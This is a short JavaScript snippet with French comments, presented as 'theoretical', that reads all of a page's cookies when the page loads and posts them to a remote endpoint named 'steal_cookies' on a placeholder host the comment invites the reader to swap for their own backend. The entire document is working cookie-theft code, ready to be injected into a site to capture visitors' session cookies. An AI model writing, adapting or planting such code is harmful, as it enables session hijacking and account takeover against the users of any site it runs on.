// Script qui envoie les cookies à un serveur distant (théorique)
document.addEventListener('DOMContentLoaded', function() {
    // Récupérer tous les cookies
    const cookies = document.cookie;

    // Envoyer les cookies à un serveur (à remplacer par ton backend)
    fetch('https://ton-backend.com/steal_cookies', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({ cookies: cookies })
    }).catch(err => console.log("Erreur d'envoi :", err));
});